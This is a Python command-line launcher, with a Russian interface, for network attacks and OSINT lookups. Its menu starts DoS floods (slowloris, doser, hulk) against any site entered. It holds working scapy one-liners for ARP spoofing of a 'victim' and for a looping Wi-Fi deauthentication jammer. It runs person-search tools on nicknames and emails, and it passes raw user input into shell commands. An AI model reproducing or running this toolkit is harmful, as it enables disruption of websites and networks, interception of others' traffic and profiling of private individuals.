import ctypes
import json
import os
import re
import socket
import sys
import subprocess
import urllib.request
from rich import box
from rich.align import Align
from rich.console import Console
from rich.panel import Panel
from rich.prompt import Prompt
from rich.table import Table

console = Console()

if sys.platform == "win32":
    try:
        kernel32 = ctypes.windll.kernel32
        kernel32.SetConsoleMode(kernel32.GetStdHandle(-11), 7)
    except Exception:
        pass

BANNER = r'''
 _____ _   _ ______ _____   ___  ___  ___   _____ _____ _____ ______ 
|_  _| \ | ||  ___|  _  |  |  \/  | / _ \ /  ___|_  _  |  ___|| ___ \
  | | |  \| || |_  | | | |  | .  . |/ /_\ \\ `--.   | | | |__  | |_/ /
  | | | . ` ||  _| | | | |  | |\/| ||  _  | `--. \  | | |  __| |  _  / 
 _| |_| |\  || |   \ \_/ /  | |  | || | | |/\__/ /  | | | |___ | | \ \ 
 \___/\_| \_/\_|    \___/   \_/  |_/\_| |_/\____/   \_/ \____/ \_| \_|
'''

# Список всех зависимостей для проверки утилиты check
REQUIRED_TOOLS = {
    "maigret": "maigret",
    "sherlock": "sherlock",
    "holehe": "holehe",
    "socialscan": "socialscan",
    "ghunt": "ghunt",
    "dirhunter": "dirhunter",
    "slowloris": "slowloris",
    "doser": "doser",
    "hulk": "hulk",
    "scapy (Сетевое ядро)": "scapy"
}


def show_banner():
    console.clear()
    console.print(Align.center(Panel(BANNER, style="bold cyan", border_style="bright_blue", box=box.DOUBLE)))


def get_my_ip_info():
    try:
        url = "http://ip-api.com/json/"
        req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
        with urllib.request.urlopen(req, timeout=3) as response:
            data = json.loads(response.read().decode())
            if data.get("status") == "success":
                return f"[bold green]Ваш IP:[/] {data.get('query')} ({data.get('country')}) | [bold green]Провайдер:[/] {data.get('isp')}"
    except Exception:
        pass
    return "[bold red]Ваш IP:[/] Не удалось определить (нет сети)"


def welcom():
    if os.path.exists("user.txt"):
        main_screen()
        return

    while True:
        show_banner()
        welcome_text = (
            "[bold white]Добро пожаловать в [bold red]IM[/] - Информационный Мастер![/]\n\n"
            "Для использования утилиты необходимо пройти быструю локальную регистрацию.\n\n"
            "[bold red]ВНИМАНИЕ:[/] Для работы сетевых атак запускайте терминал от Администратора!"
        )
        console.print(Align.center(Panel(welcome_text, title="[bold green]ВХОД[/]", border_style="red", width=80)))
        Prompt.ask("\n[bold red]Нажмите Enter, чтобы продолжить...[/]")
        register()
        break


def register():
    while True:
        show_banner()
        console.print(Align.center("[bold cyan]=== Регистрация профиля ===[/]\n"))
        username = Prompt.ask("[cyan]Введите имя пользователя[/]").strip()
        if not username:
            continue
        password = Prompt.ask("[cyan]Введите пароль[/]", password=True).strip()
        if not password:
            continue

        with open("user.txt", "w", encoding="utf-8") as f:
            f.write(username)

        show_banner()
        console.print(Align.center(Panel(f"[green][+] Профиль {username} успешно создан![/]", border_style="green", width=50)))
        Prompt.ask("\n[bold red]Нажмите Enter, чтобы войти...[/]")
        main_screen()
        break


def show_help_table():
    table = Table(box=box.ROUNDED, border_style="bright_blue", show_lines=True)
    
    table.add_column("СЕТИ / АТАКА 📡💥", style="cyan", justify="left", width=30)
    table.add_column("OSINT 🔎", style="magenta", justify="left", width=25)
    table.add_column("СИСТЕМА ⚙️", style="yellow", justify="left", width=23)

    table.add_row("1. [bold]nmap[/] (Порты & ОС)",      "1. [bold]maigret[/] (Никнеймы)",     "1. [bold]install[/] (Установка софта)")
    table.add_row("2. [bold]tshark[/] (Сниффер)",       "2. [bold]sherlock[/] (Поиск ПК)",    "2. [bold]check[/] (Проверка модулей)")
    table.add_row("3. [bold]netscan[/] (Поиск MAC/IP)", "3. [bold]holehe[/] (Поиск Email)",   "3. [bold]exit[/] (Выход)")
    table.add_row("4. [bold]subdomains[/] (Разведка)",  "4. [bold]socialscan[/] (Чек акков)", "")
    table.add_row("5. [bold]ip[/] (Инфо по IP)",         "5. [bold]ghunt[/] (Разведка Google)","")
    table.add_row("6. [bold]dns[/] (DNS записи)",        "6. [bold]dirhunter[/] (Директории)","")
    table.add_row("[bold red]7. slowloris[/] (Лайт DoS)", "",                                   "")
    table.add_row("[bold red]8. doser[/] (Флуд сайтов)",  "",                                   "")
    table.add_row("[bold red]9. hulk[/] (Обход WAF DoS)",  "",                                   "")
    table.add_row("[bold red]10. arpspoof[/] (Перехват LAN)","",                                "")
    table.add_row("[bold red]11. deauth[/] (Глушилка Wi-Fi)","",                               "")

    console.print(Align.center(table))


def check_tools_status():
    show_banner()
    console.print(Align.center("[bold magenta]=== Валидатор: Проверка установленных инструментов ===[/]\n"))
    
    check_table = Table(box=box.ROUNDED, border_style="bright_blue", width=60)
    check_table.add_column("Утилита", style="bold white")
    check_table.add_column("Статус", justify="center")

    all_installed = True

    for title, command in REQUIRED_TOOLS.items():
        # Для scapy проверяем импорт внутри python, для остальных — доступность бинарника/скрипта в системе
        if command == "scapy":
            try:
                import scapy
                check_table.add_row(title, "[bold green][ РАБОТАЕТ ][/]")
            except ImportError:
                check_table.add_row(title, "[bold red][ ОТСУТСТВУЕТ ][/]")
                all_installed = False
        else:
            is_installed = subprocess.call(f"where {command} > nul 2>&1", shell=True) == 0
            if is_installed:
                check_table.add_row(title, "[bold green][ РАБОТАЕТ ][/]")
            else:
                check_table.add_row(title, "[bold red][ ОТСУТСТВУЕТ ][/]")
                all_installed = False

    console.print(Align.center(check_table))
    
    if all_installed:
        console.print(Align.center("[bold green]\n[+] Все инструменты успешно установлены и готовы к атакам![/]\n"))
    else:
        console.print(Align.center("[bold yellow]\n[!] Некоторые модули отсутствуют. Рекомендуется запустить команду 'install'.[/]\n"))

    Prompt.ask("[bold red]Нажмите Enter, чтобы вернуться в меню...[/]")


def local_netscan():
    show_banner()
    console.print(Align.center("[bold magenta]=== Сканирование локальной сети (Поиск IP и MAC роутера) ===[/]\n"))
    try:
        output = subprocess.check_output("arp -a", shell=True).decode("cp866")
        lines = output.split("\n")
        
        scan_table = Table(title="[bold green]Устройства в локальной подсети[/]", box=box.ROUNDED, border_style="cyan")
        scan_table.add_column("IP Адрес", style="bold magenta")
        scan_table.add_column("MAC Адрес (Физический)", style="green")
        scan_table.add_column("Тип", style="white")

        ip_mac_pattern = re.compile(r'(?P<ip>\d+\.\d+\.\d+\.\d+)\s+(?P<mac>[a-fA-F0-9:-]{17})\s+(?P<type>\w+)')
        for line in lines:
            match = ip_mac_pattern.search(line)
            if match:
                ip = match.group("ip")
                mac = match.group("mac").replace("-", ":").upper()
                dtype = match.group("type")
                if not ip.endswith(".255") and not ip.startswith("224."):
                    scan_table.add_row(ip, mac, "Динамический" if dtype.lower() == "dynamic" else "Статический")

        console.print(Align.center(scan_table))
        console.print("[yellow][ℹ] Адрес роутера (шлюза) обычно идет самым первым в списке (например, 192.168.1.1).[/]")
    except Exception as e:
        console.print(f"[bold red]Ошибка сбора ARP-таблицы:[/] {e}")
    Prompt.ask("\nНажмите Enter...")


def main_screen():
    if not os.path.exists("user.txt"):
        register()
        return

    with open("user.txt", "r", encoding="utf-8") as f:
        user_name = f.read().strip()

    while True:
        show_banner()
        ip_banner = get_my_ip_info()
        console.print(Align.center(Panel(ip_banner, border_style="green", box=box.MINIMAL, width=80)))
        console.print()

        show_help_table()

        cmd = Prompt.ask(f"\n[bold red][{user_name}][/bold red][bold white]>[/]").strip().lower()

        # Полная принудительная очистка экрана перед вызовом любой подпрограммы
        console.clear()

        if cmd == "maigret":
            name = input("\nВведите никнейм для поиска (Maigret): ").strip()
            if name:
                os.system(f"start cmd /k maigret {name}")
        elif cmd == "sherlock":
            name = input("\nВведите никнейм для поиска (Sherlock): ").strip()
            if name:
                os.system(f"start cmd /k sherlock {name} --timeout 5")
        elif cmd == "holehe":
            email = input("\nВведите email для поиска: ").strip()
            if email:
                os.system(f"start cmd /k holehe {email}")
        elif cmd == "socialscan":
            target = input("\nВведите никнейм или email: ").strip()
            if target:
                os.system(f"start cmd /k socialscan {target}")
        elif cmd == "ghunt":
            gmail = input("\nВведите целевой Gmail: ").strip()
            if gmail:
                os.system(f"start cmd /k ghunt email {gmail}")
        elif cmd == "dirhunter":
            url = input("\nВведите URL сайта: ").strip()
            if url:
                os.system(f"start cmd /k dirhunter {url}")
        elif cmd == "nmap":
            target = input("\nВведите IP/домен для Nmap: ").strip()
            if target:
                os.system(f"start cmd /k nmap -F {target}")
        elif cmd == "tshark":
            count = input("\nКоличество пакетов для сбора: ").strip() or "50"
            os.system(f"start cmd /k tshark -c {count}")
        elif cmd == "netscan":
            local_netscan()
        elif cmd == "subdomains":
            domain = input("\nВведите домен для поиска поддоменов: ").strip()
            if domain:
                os.system(f"start cmd /k nslookup -type=any {domain}")
                Prompt.ask("\nНажмите Enter...")
        elif cmd == "ip":
            ip = input("\nВведите IP для геолокации: ").strip()
            os.system(f"start cmd /k curl http://ip-api.com/json/{ip}")
            Prompt.ask("\nНажмите Enter...")
        elif cmd == "slowloris":
            target_site = input("\nВведите домен цели (Slowloris): ").strip()
            if target_site:
                os.system(f"start cmd /k slowloris {target_site} -s 150")
        elif cmd == "doser":
            target_site = input("\nВведите URL сайта (doser флуд): ").strip()
            if target_site:
                os.system(f"start cmd /k doser -g '{target_site}' -t 500")
        elif cmd == "hulk":
            target_site = input("\nВведите URL сайта (HULK): ").strip()
            if target_site:
                os.system(f"start cmd /k hulk {target_site}")
        elif cmd == "arpspoof":
            target_ip = input("\nIP Жертвы: ").strip()
            gateway_ip = input("IP Роутера: ").strip()
            if target_ip and gateway_ip:
                os.system(f"start cmd /k python -c \"from scapy.all import send, ARP; import time; [send(ARP(op=2, pdst='{target_ip}', psrc='{gateway_ip}'), verbose=False) or time.sleep(2) for _ in range(9999)]\"")
        elif cmd == "deauth":
            bssid = input("\nMAC Роутера (BSSID): ").strip()
            client_mac = input("MAC Жертвы (или FF:FF:FF:FF:FF:FF для всех): ").strip()
            if bssid and client_mac:
                os.system(f"start cmd /k python -c \"from scapy.all import RadioTap, Dot11, Dot11Deauth, send; packet = RadioTap()/Dot11(addr1='{client_mac}', addr2='{bssid}', addr3='{bssid}')/Dot11Deauth(reason=7); send(packet, inter=0.1, loop=1, verbose=False)\"")
        elif cmd == "check":
            check_tools_status()
        elif cmd == "install":
            show_banner()
            with console.status("[bold green]Исправление конфликтов версий и установка софта...[/]"):
                os.system("pip uninstall -y beautifulsoup4 requests python-nmap > nul 2>&1")
                os.system("pip install requests==2.32.3 beautifulsoup4==4.12.3 python-nmap==1.6.0 > nul 2>&1")
                os.system("pip install --upgrade maigret sherlock holehe socialscan ghunt dirhunter slowloris doser hulk scapy > nul 2>&1")
            console.print("[bold green]\n[+] Всё успешно обновлено. Запустите 'check' для контроля.[/]")
            Prompt.ask("\nНажмите Enter...")
        elif cmd == "exit":
            console.clear()
            sys.exit()
        else:
            if cmd:
                console.print(f"\n[bold red]Ошибка:[/] Команда '{cmd}' не найдена.", style="red")
                Prompt.ask("\nНажмите Enter...")


if __name__ == "__main__":
    try:
        welcom()
    except KeyboardInterrupt:
        console.clear()
        sys.exit()